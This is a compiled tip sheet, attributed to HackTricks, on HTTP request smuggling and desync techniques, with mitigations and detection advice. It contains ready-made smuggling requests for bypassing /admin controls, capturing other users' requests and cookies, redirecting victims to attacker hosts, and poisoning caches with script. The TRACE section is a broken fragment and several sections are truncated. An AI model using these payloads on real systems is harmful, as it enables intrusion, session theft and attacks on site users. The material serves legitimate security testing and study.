# HTTP Request Smuggling — Tips

124 tips, payloads and methodology notes.

## HTTP Connection Request Smuggling

**HTTP connection request smuggling** is a **connection-state / routing** problem rather than a classic CL.TE/TE.CL parser discrepancy. The bug appears when a front-end decides **where a connection is allowed to go only once**, then silently reuses that same TCP/TLS connection for later requests with a different `Host` or `:authority`. If you need the classic length-confusion variants, see [HTTP Request Smuggling / HTTP Desync Attack](http-request-smuggling/README.md) and [Request Smuggling in HTTP/2 Downgrades](http-request-smuggling/request-smuggling-in-http-2-downgrades.md).

> Source: HackTricks

---

## Browser-Powered Connection-State Abuse (2022-2025)

The most practical modern variant is **browser-powered** exploitation. A victim first opens a legitimate connection to an attacker-controlled or attacker-triggered origin, and the browser later **reuses or coalesces** that connection for a different authority.

> Source: HackTricks

---

## Coalescing preconditions worth checking

For HTTP/2 and HTTP/3, prioritize targets where several hostnames share the same edge infrastructure: - The certificate presented on the existing connection is valid for **both** the attacker-controlled hostname and the target hostname. - For classic HTTP/2 coalescing, browsers commonly require the hostnames to resolve to the **same edge / overlapping IP set**. - **ORIGIN frames** can further expand which authorities are considered reusable on an existing HTTP/2 connection, so “same IP” is **not** the whole story anymore. - Shared **CDNs, API gateways, WAFs, service meshes, Alt-Svc / HTTP/3 endpoints**, and wildcard certificates increase the odds of cross-origin reuse. - The front-end performs **routing or host validation only once** instead of per request / per stream.

> Source: HackTricks

---

## High-value chains

Connection-state flaws combine particularly well with: - **Internal virtual-host enumeration** and access to admin panels or preview environments. - **Host header attacks** such as password-reset poisoning or cache poisoning on an internal / alternate vhost. - **Client-side desync** and browser-assisted queue poisoning techniques from [Browser HTTP Request Smuggling](http-request-smuggling/browser-http-request-smuggling.md). - **HTTP/2 downgrade gadgets** from [Request Smuggling in HTTP/2 Downgrades](http-request-smuggling/request-smuggling-in-http-2-downgrades.md) when you need a second primitive to poison a shared back-end connection.

> Source: HackTricks

---

## HTTP/1.1 manual probe

```bash
printf 'GET / HTTP/1.1\r\nHost: public.example\r\nConnection: keep-alive\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal.example\r\nConnection: close\r\n\r\n' \ | openssl s_client -quiet -connect target:443
```

If the second response clearly belongs to `internal.example`, or if back-end behavior changes only when both requests share one socket, investigate further.

> Source: HackTricks

---

## First-request Validation

When routing requests, reverse proxies often depend on the **Host** header (or **`:authority`** in HTTP/2) to decide the destination back-end server and whether that destination is allowed. A recurring bug class is that this whitelist is **only enforced on the first request on a connection**. After that, the front-end trusts the connection itself instead of re-validating each request:

```http
GET / HTTP/1.1 Host: allowed-external-host.example GET /admin HTTP/1.1 Host: internal-only.example
```

This turns connection reuse into an SSRF-like primitive against **internal virtual hosts**, admin panels, debug routes, and alternate tenants sharing the same edge.

> Source: HackTricks

---

## Why this is different from classic desyncs

- **No CL/TE ambiguity is required.** The dangerous behavior is the **routing/authorization decision being cached per connection**. - **Reuse is mandatory.** If the front-end or browser opens a new connection for the second request, the attack dies. - **False positives are common.** Ordinary HTTP pipelining/reuse can look suspicious, so re-test the same request on a brand-new connection and compare the response origin, headers, and status code.

> Source: HackTricks

---

## HTTP Connection Request Smuggling — Mitigations

- Re-validate **`Host` / `:authority` on every request and every HTTP/2 stream**, not just once per socket. - Keep **internal and external hostnames** on separate certificates / origin sets / Alt-Svc advertisements when possible. - Return **`421 Misdirected Request`** when a reused connection is not authoritative for the new origin. - Strip or hard-code **`Upgrade: h2c`** at the edge unless it is explicitly required. - Where feasible, avoid reusing a single privileged upstream connection across unrelated tenants or trust zones.

> Source: HackTricks

---

## Related State-Transition Abuse: `h2c` Upgrade Tunnelling

A closely related bug appears when a front-end forwards **`Upgrade: h2c`** and, after the `101 Switching Protocols`, stops inspecting the traffic and simply tunnels bytes to the back end. In practice, the proxy may enforce routing / ACLs only on the **initial HTTP/1.1 request**, after which the attacker speaks raw clear-text HTTP/2 directly to the internal service.

```http
GET / HTTP/1.1 Host: public.example Connection: Upgrade, HTTP2-Settings Upgrade: h2c HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA
```

This is worth testing on reverse proxies that support upgrade-style tunnelling or permissive `proxy_pass` rules.

> Source: HackTricks

---

## Tooling

- **HTTP Request Smuggler** (Burp) – useful for **connection-state probes**, hidden-HTTP/2 testing, browser-powered desync work, and modern parser-discrepancy detection. - **`http2smugl`** – purpose-built for finding **HTTP/2 → HTTP/1.1 downgrade** smuggling paths and related request poisoning opportunities. - **`smugglefuzz`** – a **Go-based** downgrade smuggling scanner with customizable gadget lists and fast bulk probing. - **`h2cSmuggler`** – focuses on `Upgrade: h2c` tunnelling mistakes that bypass front-end ACLs.

> Source: HackTricks

---

## Abusing TRACE via HTTP Response Splitting <a href="#exploiting-web-cache-poisoning-via-http-request-smuggling" id="exploiting-web-cache-poisoning-via-http-request-smuggling"></a>

XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXHTTP/1.1 200 Ok\r\n Content-Type: text/html\r\n Cache-Control: max-age=1000000\r\n Content-Length: 44\r\n \r\n <script>alert("response splitting")</script> ``` Will generate these responses (note how the HEAD response has a Content-Length making the TRACE response part of the HEAD body and once the HEAD Content-Length ends a valid HTTP response is smuggled): ``` HTTP/1.1 200 OK Content-Type: text/html Content-Length: 0 HTTP/1.1 200 OK Content-Type: text/html Content-Length: 165 HTTP/1.1 200 OK Content-Type: text/plain Content-Length: 243 SOME_PADDINGXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXHTTP/1.1 200 Ok Content-Type: text/html Cache-Control: max-age=1000000 Content-Length: 50 <script>alert(“arbitrary response”)</script> ```
```

> Source: HackTricks

---

## Anomaly-driven discovery

Do not discard "weird but unclassified" results. Log mixed text/binary output, duplicated HTML documents, NUL-filled leaks, inline HTTP status lines/headers, and multiple responses to clean single requests. These anomalies can reveal memory disclosure, response forking, or fresh cross-request contamination primitives even when the original probe was not designed as a desync test.

> Source: HackTricks

---

## Capturing other users' requests <a href="#capturing-other-users-requests" id="capturing-other-users-requests"></a>

It's feasible to capture the requests of the next user by appending a specific request as the value of a parameter during a POST operation. Here's how this can be accomplished: By appending the following request as the value of a parameter, you can store the subsequent client's request:

```
POST / HTTP/1.1 Host: ac031feb1eca352f8012bbe900fa00a1.web-security-academy.net Content-Type: application/x-www-form-urlencoded Content-Length: 319 Connection: keep-alive Cookie: session=4X6SWQeR8KiOPZPF2Gpca2IKeA1v4KYi Transfer-Encoding: chunked 0 POST /post/comment HTTP/1.1 Host: ac031feb1eca352f8012bbe900fa00a1.web-security-academy.net Content-Length: 659 Content-Type: application/x-www-form-urlencoded Cookie: session=4X6SWQeR8KiOPZPF2Gpca2IKeA1v4KYi csrf=gpGAVAbj7pKq7VfFh45CAICeFCnancCM&postId=4&name=asdfghjklo&email=email%40email.com&comment=
```

In this scenario, the **comment parameter** is intended to store the contents within a post's comment section on a publicly accessible page. Consequently, the subsequent request's contents will appear as a comment. However, this technique has limitations. Generally, it captures data only up to the parameter delimiter used in the smuggled request. …

> Source: HackTricks

---

## Circumventing Front-End Security via HTTP Request Smuggling

Sometimes, front-end proxies enforce security measures, scrutinizing incoming requests. However, these measures can be circumvented by exploiting HTTP Request Smuggling, allowing unauthorized access to restricted endpoints. For instance, accessing `/admin` might be prohibited externally, with the front-end proxy actively blocking such attempts. Nonetheless, this proxy may neglect to inspect embedded requests within a smuggled HTTP request, leaving a loophole for bypassing these restrictions. Consider the following examples illustrating how HTTP Request Smuggling can be used to bypass front-end security controls, specifically targeting the `/admin` path which is typically guarded by the front-end proxy: **CL.TE Example**

```
POST / HTTP/1.1 Host: [redacted].web-security-academy.net Cookie: session=[redacted] Connection: keep-alive Content-Type: application/x-www-form-urlencoded Content-Length: 67 Transfer-Encoding: chunked 0 GET /admin HTTP/1.1 Host: localhost Content-Length: 10 x=
```

In the CL.TE attack, the `Content-Length` header is leveraged for the initial request, while the subsequent embedded request utilizes the `Transfer-Encoding: chunked` header. The front-end proxy …

> Source: HackTricks

---

## Exploiting On-site Redirects with HTTP Request Smuggling <a href="#exploiting-on-site-redirects-with-http-request-smuggling" id="exploiting-on-site-redirects-with-http-request-smuggling"></a>

Applications often redirect from one URL to another by using the hostname from the `Host` header in the redirect URL. This is common with web servers like Apache and IIS. For instance, requesting a folder without a trailing slash results in a redirect to include the slash:

```
GET /home HTTP/1.1 Host: normal-website.com
```

Results in:

```
HTTP/1.1 301 Moved Permanently Location: https://normal-website.com/home/
```

Though seemingly harmless, this behavior can be manipulated using HTTP request smuggling to redirect users to an external site. For example:

```
POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 54 Connection: keep-alive Transfer-Encoding: chunked 0 GET /home HTTP/1.1 Host: attacker-website.com Foo: X
```

This smuggled request could cause the next processed user request to be redirected to an attacker-controlled website:

```
GET /home HTTP/1.1 Host: attacker-website.com Foo: XGET /scripts/include.js HTTP/1.1 Host: vulnerable-website.com
```

Results in:

```
HTTP/1.1 301 Moved Permanently Location: https://attacker-website.com/home/
```

In this scenario, a user's request for a JavaScript file is hijacked. The attacker can potentially compromise the user by …

> Source: HackTricks

---

## Exploiting Web Cache Poisoning via HTTP Request Smuggling <a href="#exploiting-web-cache-poisoning-via-http-request-smuggling" id="exploiting-web-cache-poisoning-via-http-request-smuggling"></a>

Web cache poisoning can be executed if any component of the **front-end infrastructure caches content**, typically to enhance performance. By manipulating the server's response, it's possible to **poison the cache**. Previously, we observed how server responses could be altered to return a 404 error (refer to [Basic Examples](#basic-examples)). Similarly, it’s feasible to trick the server into delivering `/index.html` content in response to a request for `/static/include.js`. Consequently, the `/static/include.js` content gets replaced in the cache with that of `/index.html`, rendering `/static/include.js` inaccessible to users, potentially leading to a Denial of Service (DoS). This technique becomes particularly potent if an **Open Redirect vulnerability** is discovered or if there's an **on-site redirect to an open redirect**. Such vulnerabilities can be exploited to replace the cached content of `/static/include.js` with a script under the attacker's control, essentially enabling a widespread Cross-Site Scripting (XSS) attack against all clients requesting the updated `/static/include.js`. Below is an illustration of exploiting **cache poisoning combined with an on-site …

> Source: HackTricks

---

## Revealing front-end request rewriting <a href="#revealing-front-end-request-rewriting" id="revealing-front-end-request-rewriting"></a>

Applications often employ a **front-end server** to modify incoming requests before passing them to the back-end server. A typical modification involves adding headers, such as `X-Forwarded-For: <IP of the client>`, to relay the client's IP to the back-end. Understanding these modifications can be crucial, as it might reveal ways to **bypass protections** or **uncover concealed information or endpoints**. To investigate how a proxy alters a request, locate a POST parameter that the back-end echoes in the response. Then, craft a request, using this parameter last, similar to the following:

```
POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 130 Connection: keep-alive Transfer-Encoding: chunked 0 POST /search HTTP/1.1 Host: vulnerable-website.com Content-Type: application/x-www-form-urlencoded Content-Length: 100 search=
```

In this structure, subsequent request components are appended after `search=`, which is the parameter reflected in the response. This reflection will expose the headers of the subsequent request. It's important to align the `Content-Length` header of the nested request with the actual content length. Starting with a small value and incrementing …

> Source: HackTricks

---

## HTTP/0.9

> [!CAUTION] > In case the user content is reflected in a response with a **`Content-type`** such as **`text/plain`**, preventing the execution of the XSS. If the server support **HTTP/0.9 it might be possible to bypass this**! The version HTTP/0.9 was previously to the 1.0 and only uses **GET** verbs and **doesn’t** respond with **headers**, just the body. In [**this writeup**](https://mizu.re/post/twisty-python), this was abused with a request smuggling and a **vulnerable endpoint that will reply with the input of the user** to smuggle a request with HTTP/0.9. The parameter that will be reflected in the response contained a **fake HTTP/1.1 response (with headers and body)** so the response will contain valid executable JS code with a `Content-Type` of `text/html`.

> Source: HackTricks

---

## Using HTTP request smuggling to perform web cache deception <a href="#using-http-request-smuggling-to-perform-web-cache-deception" id="using-http-request-smuggling-to-perform-web-cache-deception"></a>

> **What is the difference between web cache poisoning and web cache deception?** > > - In **web cache poisoning**, the attacker causes the application to store some malicious content in the cache, and this content is served from the cache to other application users. > - In **web cache deception**, the attacker causes the application to store some sensitive content belonging to another user in the cache, and the attacker then retrieves this content from the cache. The attacker crafts a smuggled request that fetches sensitive user-specific content. Consider the following example:

```markdown
`POST / HTTP/1.1`\ `Host: vulnerable-website.com`\ `Connection: keep-alive`\ `Content-Length: 43`\ `Transfer-Encoding: chunked`\ `` \ `0`\ ``\ `GET /private/messages HTTP/1.1`\ `Foo: X`
```

If this smuggled request poisons a cache entry intended for static content (e.g., `/someimage.png`), the victim's sensitive data from `/private/messages` might be cached under the static content's cache entry. Consequently, the attacker could potentially retrieve these cached sensitive data.

> Source: HackTricks

---

## Weaponizing HTTP Request Smuggling with HTTP Response Desynchronisation

Have you found some HTTP Request Smuggling vulnerability and you don't know how to exploit it. Try these other method of exploitation:

> Source: HackTricks

---

## Dangling-byte Response Queue Poisoning

Classic response-queue poisoning often fails because the back-end emits **two responses immediately**, the front-end over-reads into the second one, and resets the connection (the **stacked-response** problem). A strong workaround is to smuggle an **incomplete inner request** whose declared body is missing **exactly one byte**. When the victim later sends `GET /victim...`, the first byte (`G`) completes the smuggled body's missing byte and the remaining bytes (`ET /victim...`) are parsed separately, shifting the response queue without the original race. The next attacker request can then receive the victim response. This works best on method-agnostic back-ends and is one of the most reliable modern RQP upgrades.

```http
POST / HTTP/1.1 Host: target Content-Type: multipart/byteranges; Content-Length: 123 POST /smuggled HTTP/1.1 Host: target Content-Length: 1
```

For full response-side variants, content-confusion chains, and cache-poisoning escalations, review the dedicated response desync page above.

> Source: HackTricks

---

## Basic Examples

> [!TIP] > When trying to exploit this with Burp Suite **disable `Update Content-Length` and `Normalize HTTP/1 line endings`** in the repeater because some gadgets abuse newlines, carriage returns and malformed content-lengths. HTTP request smuggling attacks are crafted by sending ambiguous requests that exploit discrepancies in how front-end and back-end servers interpret the `Content-Length` (CL) and `Transfer-Encoding` (TE) headers. These attacks can manifest in different forms, primarily as **CL.TE**, **TE.CL**, and **TE.TE**. Each type represents a unique combination of how the front-end and back-end servers prioritize these headers. The vulnerabilities arise from the servers processing the same request in different ways, leading to unexpected and potentially malicious outcomes.

> Source: HackTricks

---

## **CL.0 Scenario**

- Refers to scenarios where the `Content-Length` header is present and has a value other than zero, indicating that the request body has content. The back-end ignores the `Content-Length` header (which is treated as 0), but the front-end parses it. - It's crucial in understanding and crafting smuggling attacks, as it influences how servers determine the end of a request. - **Example:**

```
POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 16 Connection: keep-alive Non-Empty Body
```

> Source: HackTricks

---

## **CL.CL Scenario (Content-Length used by both Front-End and Back-End)**

- Both servers process the request based solely on the `Content-Length` header. - This scenario typically does not lead to smuggling, as there's alignment in how both servers interpret the request length. - **Example:**

```
POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 16 Connection: keep-alive Normal Request
```

> Source: HackTricks

---

## Breaking the web server

This technique is also useful in scenarios where it's possible to **break a web server while reading the initial HTTP data** but **without closing the connection**. This way, the **body** of the HTTP request will be considered the **next HTTP request**. For example, as explained in [**this writeup**](https://mizu.re/post/twisty-python), In Werkzeug it was possible to send some **Unicode** characters and it will make the server **break**. However, if the HTTP connection was created with the header **`Connection: keep-alive`**, the body of the request won’t be read and the connection will still be open, so the **body** of the request will be treated as the **next HTTP request**.

> Source: HackTricks

---

## CL.TE Vulnerability (Content-Length used by Front-End, Transfer-Encoding used by Back-End)

- **Front-End (CL):** Processes the request based on the `Content-Length` header. - **Back-End (TE):** Processes the request based on the `Transfer-Encoding` header. - **Attack Scenario:** - The attacker sends a request where the `Content-Length` header's value does not match the actual content length. - The front-end server forwards the entire request to the back-end, based on the `Content-Length` value. - The back-end server processes the request as chunked due to the `Transfer-Encoding: chunked` header, interpreting the remaining data as a separate, subsequent request. - **Example:**

```
POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 30 Connection: keep-alive Transfer-Encoding: chunked 0 GET /404 HTTP/1.1 Foo: x
```

> Source: HackTricks

---

## Emerging trigger families (2026)

Recent large-scale desync research produced several reusable **non-classic triggers** worth testing in addition to CL.TE / TE.CL / TE.0: - **HTTP/1.0 + `Transfer-Encoding`**: some chains change framing as soon as `Transfer-Encoding` exists, even when the value is not `chunked`. `Transfer-Encoding: gzip` was enough to trigger CL.0-style desyncs because one hop still honored `Content-Length` while another treated the HTTP/1.0 message as faulty framed. - **Response-only semantics inside requests**: `Content-Type: multipart/byteranges` can behave like a CL.0 trigger when one component reuses response-side multipart logic and effectively treats the request as bodyless while another still honors `Content-Length`. This generalizes into **Shared-Parser Confusion**: also test response-oriented features such as `Location`, `Set-Cookie`, `Range`, cache invalidation, and CONNECT tunnel state changes inside requests. - **Dual-matching `Content-Length`**: some servers treat **any duplicate `Content-Length`** as “no body”, even when both values are identical, valid, and exactly match the body size. Another hop may accept the shared length, creating a CL.0-like desync with otherwise clean …

> Source: HackTricks

---

## Forcing via hop-by-hop headers

Abusing hop-by-hop headers you could indicate the proxy to **delete the header Content-Length or Transfer-Encoding so a HTTP request smuggling is possible to abuse**.

```
Connection: Content-Length
```

For **more information about hop-by-hop headers** visit:

> Source: HackTricks

---

## TE.0 Scenario

- Like the previous one but using TE - Technique [reported here](https://www.bugcrowd.com/blog/unveiling-te-0-http-request-smuggling-discovering-a-critical-vulnerability-in-thousands-of-google-cloud-websites/) - **Example**:

```
OPTIONS / HTTP/1.1 Host: {HOST} Accept-Encoding: gzip, deflate, br Accept: */* Accept-Language: en-US;q=0.9,en;q=0.8 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.122 Safari/537.36 Transfer-Encoding: chunked Connection: keep-alive 50 GET <http://our-collaborator-server/> HTTP/1.1 x: X 0 EMPTY_LINE_HERE EMPTY_LINE_HERE
```

> Source: HackTricks

---

## TE.CL Vulnerability (Transfer-Encoding used by Front-End, Content-Length used by Back-End)

- **Front-End (TE):** Processes the request based on the `Transfer-Encoding` header. - **Back-End (CL):** Processes the request based on the `Content-Length` header. - **Attack Scenario:** - The attacker sends a chunked request where the chunk size (`7b`) and actual content length (`Content-Length: 4`) do not align. - The front-end server, honoring `Transfer-Encoding`, forwards the entire request to the back-end. - The back-end server, respecting `Content-Length`, processes only the initial part of the request (`7b` bytes), leaving the rest as part of an unintended subsequent request. - **Example:**

```
POST / HTTP/1.1 Host: vulnerable-website.com Content-Length: 4 Connection: keep-alive Transfer-Encoding: chunked 7b GET /404 HTTP/1.1 Host: vulnerable-website.com Content-Type: application/x-www-form-urlencoded Content-Length: 30 x= 0
```

> Source: HackTricks

---

## TE.TE Vulnerability (Transfer-Encoding used by both, with obfuscation)

- **Servers:** Both support `Transfer-Encoding`, but one can be tricked into ignoring it via obfuscation. - **Attack Scenario:** - The attacker sends a request with obfuscated `Transfer-Encoding` headers. - Depending on which server (front-end or back-end) fails to recognize the obfuscation, a CL.TE or TE.CL vulnerability may be exploited. - The unprocessed part of the request, as seen by one of the servers, becomes part of a subsequent request, leading to smuggling. - **Example:**

```
POST / HTTP/1.1 Host: vulnerable-website.com Transfer-Encoding: xchunked Transfer-Encoding : chunked Transfer-Encoding: chunked Transfer-Encoding: x Transfer-Encoding: chunked Transfer-Encoding: x Transfer-Encoding:[tab]chunked [space]Transfer-Encoding: chunked X: X[\n]Transfer-Encoding: chunked Transfer-Encoding : chunked
```

> Source: HackTricks

---

## CRLF-powered request splitting and desynchronization

If attacker-controlled data is URL-decoded before a reverse proxy copies it into an upstream HTTP/1 request, `%0d%0a` stops being just response/header injection and becomes a request-smuggling primitive. A common example is Nginx `proxy_pass http://backend$uri;`, because `$uri` is normalized before the upstream request is constructed. The same sink can hide in regex captures, query parameters, cookie values, or custom upstream headers populated from request data. See also [CRLF (%0D%0A) Injection](../crlf-0d-0a.md).

> Source: HackTricks

---

## Clean probes vs dirty probes

Do not treat “two responses came back” as proof by itself. If the trigger is ambiguous enough that the target could legitimately parse it as **two pipelined requests**, you may have only observed normal HTTP/1.1 behavior. Prefer **clean probes**: RFC-compliant requests with one unambiguous body boundary. If a clean request still causes a second response, or changes a later victim response, that is a much stronger desync signal.

> Source: HackTricks

---

## Detection notes

- Prefer payloads that should trigger a **distinct upstream status code** if the injected bytes reached the back end: invalid HTTP version (`505`), unsupported `Transfer-Encoding` (`501`), invalid `Expect` (`417`), or a malformed `Content-Length` (`400`). - If `CRLFCRLF` immediately causes `400` and connection close, do **not** discard the sink yet: some targets still allow **single-header injection**, which is enough for `CL.TE` or request-tunnelling style desyncs. - Do not limit testing to the path. In real targets the vulnerable value may be copied into the upstream request line from a **cookie/session token**, or injected into a **custom upstream header** first and only later broken out into a second request.

> Source: HackTricks

---

## Escalation patterns

- **Request splitting / response queue poisoning:** if two CRLF pairs survive, terminate the first header block and append a complete second request. One front-end request then becomes two back-end requests, shifting the response queue and enabling cross-user response theft, cache poisoning, and sometimes cross-tenant leakage when the smuggled `Host` can be changed on shared CDN infrastructure. - **Single-header fallback -> CRLF-powered `CL.TE`:** if only one injected header survives, add `Transfer-Encoding: chunked` while the front end still honors a normal `Content-Length`. An incomplete chunk is a strong confirmation probe because the back end waits for more body bytes; exploitation is the usual `0\r\n\r\n<smuggled-prefix>` pattern that consumes the next request on the reused connection. - **Blind request-tunnelling disclosure with `Expect`:** when the inner request is processed on a private upstream but the response is normally hidden, inject `Expect: 100-continue`. Some Nginx flows relay the unexpected `100 Continue` plus the tunneled response, which also enables bypass of front-end-only ACLs by placing an allowed path in the outer request and a protected path in the inner …

> Source: HackTricks

---

## Generic cross-request contamination detection

Timing probes are still useful for CL.TE / TE.CL deadlocks, but newer tooling also looks for any reproducible **cross-request contamination** instead of guessing the desync class first. Record a stable **control/victim** request and its normal response, send a candidate trigger on a **separate connection**, then immediately repeat the same victim request. If the victim response changes reproducibly, request isolation is broken even if you do not yet know whether the bug is CL.0, TE.0, response-queue poisoning, or something stranger. A good classification trick is to place a **recognizable request** in the apparent body and look for a distinctive downstream response. For example, `GET / HTTP/777` should provoke `505 HTTP Version Not Supported`, and a smuggled `TRACE` request can reflect escaped bytes back in the response. This finds unknown desync classes without hard-coding the parser discrepancy first.

> Source: HackTricks

---

## HTTP Request Smuggling Vulnerability Testing

After confirming the effectiveness of timing techniques, it's crucial to verify if client requests can be manipulated. A straightforward method is to attempt poisoning your requests, for instance, making a request to `/` yield a 404 response. The `CL.TE` and `TE.CL` examples previously discussed in [Basic Examples](#basic-examples) demonstrate how to poison a client's request to elicit a 404 response, despite the client aiming to access a different resource. **Key Considerations** When testing for request smuggling vulnerabilities by interfering with other requests, bear in mind: - **Distinct Network Connections:** The "attack" and "normal" requests should be dispatched over separate network connections. Utilizing the same connection for both doesn't validate the vulnerability's presence. - **Consistent URL and Parameters:** Aim to use identical URLs and parameter names for both requests. Modern applications often route requests to specific back-end servers based on URL and parameters. Matching these increases the likelihood that both requests are processed by the same server, a prerequisite for a successful attack. - **Timing and Racing Conditions:** The "normal" request, meant …

> Source: HackTricks

---

## Protocol-ruler transformation detection

If the back-end has a sharp **maximum header length**, use that limit as a black-box ruler to detect front-end rewriting even when no header is reflected. Measure the largest accepted header value, replace a couple of known bytes with a candidate byte sequence, and measure again. If two bytes make the acceptance boundary shrink by ~10 bytes, the front-end likely expanded or normalized them before forwarding. This is useful for finding Unicode/mojibake rewrites, header dropping/overrides, and spoofing-header normalization that can later produce FE↔BE parser disagreement.

```http
GET / HTTP/1.1 Host: target A: AAA...{64040} -> 200 GET / HTTP/1.1 Host: target A: AAA...{64041} -> 400
```

```http
GET / HTTP/1.1 Host: target A: <candidate-bytes>AAA...{64030} -> 200
```

> [!TIP] > If you want to automate **trigger generation, permutation, and validation** instead of only manual probing, check [AI-Assisted Fuzzing & Automated Vulnerability Discovery](../../AI/AI-Assisted-Fuzzing-and-Vulnerability-Discovery.md) for the generalized LLM/evaluator patterns behind HTTP Terminator.

> Source: HackTricks

---

## Distinguishing HTTP/1.1 pipelining artifacts vs genuine request smuggling

Connection reuse (keep-alive) and pipelining can easily produce illusions of "smuggling" in testing tools that send multiple requests on the same socket. Learn to separate harmless client-side artifacts from real server-side desync.

> Source: HackTricks

---

## Client‑side desync constraints

If you’re targeting browser-powered/client-side desync, the malicious request must be sendable by a browser cross-origin. Header obfuscation tricks won’t work. Focus on primitives reachable via navigation/fetch, and then pivot to cache poisoning, header disclosure, or front-end control bypass where downstream components reflect or cache responses. For background and end-to-end workflows:

> Source: HackTricks

---

## Connection‑locked request smuggling (reuse-required)

Some front-ends only reuse the upstream connection when the client reuses theirs. Real smuggling exists but is conditional on client-side reuse. To distinguish and prove impact: - Prove the server-side bug - Use the HTTP/2 nested-response check, or - Use partial-requests to show the FE only reuses upstream when the client does. - Show real impact even if direct cross-user socket abuse is blocked: - Cache poisoning: poison shared caches via the desync so responses affect other users. - Internal header disclosure: reflect FE-injected headers (e.g., auth/trust headers) and pivot to auth bypass. - Bypass FE controls: smuggle restricted paths/methods past the front-end. - Host-header abuse: combine with host routing quirks to pivot to internal vhosts. - Operator workflow - Reproduce with controlled reuse (Turbo Intruder `requestsPerConnection=2`, or Burp Repeater tab group → "Send group in sequence (single connection)"). - Then chain to cache/header-leak/control-bypass primitives and demonstrate cross-user or authorization impact. > See also connection‑state attacks, which are closely related but not technically smuggling: > >

> Source: HackTricks

---

## Why pipelining creates classic false positives

HTTP/1.1 reuses a single TCP/TLS connection and concatenates requests and responses on the same stream. In pipelining, the client sends multiple requests back-to-back and relies on in-order responses. A common false-positive is to resend a malformed CL.0-style payload twice on a single connection:

```
POST / HTTP/1.1 Host: hackxor.net Content_Length: 47 GET /robots.txt HTTP/1.1 X: Y
```

Responses may look like:

```
HTTP/1.1 200 OK Content-Type: text/html
```

```
HTTP/1.1 200 OK Content-Type: text/plain User-agent: * Disallow: /settings
```

If the server ignored the malformed `Content_Length`, there is no FE↔BE desync. With reuse, your client actually sent this byte-stream, which the server parsed as two independent requests:

```
POST / HTTP/1.1 Host: hackxor.net Content_Length: 47 GET /robots.txt HTTP/1.1 X: YPOST / HTTP/1.1 Host: hackxor.net Content_Length: 47 GET /robots.txt HTTP/1.1 X: Y
```

Impact: none. You just desynced your client from the server framing. > [!TIP] > Burp modules that depend on reuse/pipelining: Turbo Intruder with `requestsPerConnection>1`, Intruder with "HTTP/1 connection reuse", Repeater "Send group in sequence (single connection)" or "Enable connection …

> Source: HackTricks

---

## Finding HTTP Request Smuggling

Identifying HTTP request smuggling vulnerabilities can often be achieved using timing techniques, which rely on observing how long it takes for the server to respond to manipulated requests. These techniques are particularly useful for detecting CL.TE and TE.CL vulnerabilities. Besides these methods, there are other strategies and tools that can be used to find such vulnerabilities:

> Source: HackTricks

---

## Finding CL.TE Vulnerabilities Using Timing Techniques

- **Method:** - Send a TE.CL probe whose back end, if vulnerable, waits for the remaining bytes implied by `Content-Length`. - **Example:**

```
POST / HTTP/1.1 Host: vulnerable-website.com Transfer-Encoding: chunked Connection: keep-alive Content-Length: 4 1 A 0
```

- **Observation:** - The front-end server processes the request based on `Content-Length` and cuts off the message prematurely. - The back-end server, expecting a chunked message, waits for the next chunk that never arrives, causing a delay. - **Indicators:** - Timeouts or long delays in response. - Receiving a 400 Bad Request error from the back-end server, sometimes with detailed server information.

> Source: HackTricks

---

## Finding TE.CL Vulnerabilities Using Timing Techniques

- **Method:** - Send a request that, if the application is vulnerable, will cause the back-end server to wait for additional data. - **Example:**

```
POST / HTTP/1.1 Host: vulnerable-website.com Transfer-Encoding: chunked Connection: keep-alive Content-Length: 6 0 X
```

- **Observation:** - The front-end server processes the request based on `Transfer-Encoding` and forwards the entire message. - The back-end server, expecting a message based on `Content-Length`, waits for additional data that never arrives, causing a delay.

> Source: HackTricks

---

## Other Methods to Find Vulnerabilities

- **Differential Response Analysis:** - Send slightly varied versions of a request and observe if the server responses differ in an unexpected way, indicating a parsing discrepancy. - **Using Automated Tools:** - Tools like Burp Suite's 'HTTP Request Smuggler' extension can automatically test for these vulnerabilities by sending various forms of ambiguous requests and analyzing the responses. - **Content-Length Variance Tests:** - Send requests with varying `Content-Length` values that are not aligned with the actual content length and observe how the server handles such mismatches. - **Transfer-Encoding Variance Tests:** - Send requests with obfuscated or malformed `Transfer-Encoding` headers and monitor how differently the front-end and back-end servers respond to such manipulations.

> Source: HackTricks

---

## Reverse-proxy parsing footguns (Pingora 2026)

Several 2026 Pingora bugs are useful because they show **desync primitives beyond classic CL.TE / TE.CL**. The reusable lesson is: whenever a proxy **stops parsing too early**, **normalizes `Transfer-Encoding` differently from the backend**, or **falls back to read-until-close for request bodies**, you may get FE↔BE desync even without a traditional CL/TE ambiguity.

> Source: HackTricks

---

## Premature `Upgrade` passthrough

If a reverse proxy **switches to raw tunnel / passthrough mode as soon as it sees an `Upgrade` header**, without waiting for the backend to confirm the switch with **`101 Switching Protocols`**, you can smuggle a second request in the same TCP stream:

```http
GET / HTTP/1.1 Host: target.com Upgrade: anything Content-Length: 0 GET /admin HTTP/1.1 Host: target.com
```

The front-end parses only the first request, then forwards the rest as raw bytes. The backend parses the appended bytes as a new request from the proxy's trusted IP. This is especially useful to: - Bypass proxy ACLs, WAF rules, auth checks, and rate limits. - Reach internal-only endpoints that trust the reverse proxy IP. - Trigger cross-user response queue poisoning on reused backend connections. When auditing proxies, always test whether **any** `Upgrade` value triggers passthrough, and verify whether the switch happens **before** or **after** the backend replies with `101`.

> Source: HackTricks

---

## Related cache poisoning primitive: path-only cache keys

The same Pingora audit also exposed a dangerous reverse-proxy cache anti-pattern: deriving the cache key **only from the URI path**, while ignoring **Host**, scheme, or port. In multi-tenant or multi-vhost deployments, different hosts can then collide on the same cache entry:

```http
GET /api/data HTTP/1.1 Host: evil.com
```

```http
GET /api/data HTTP/1.1 Host: victim.com
```

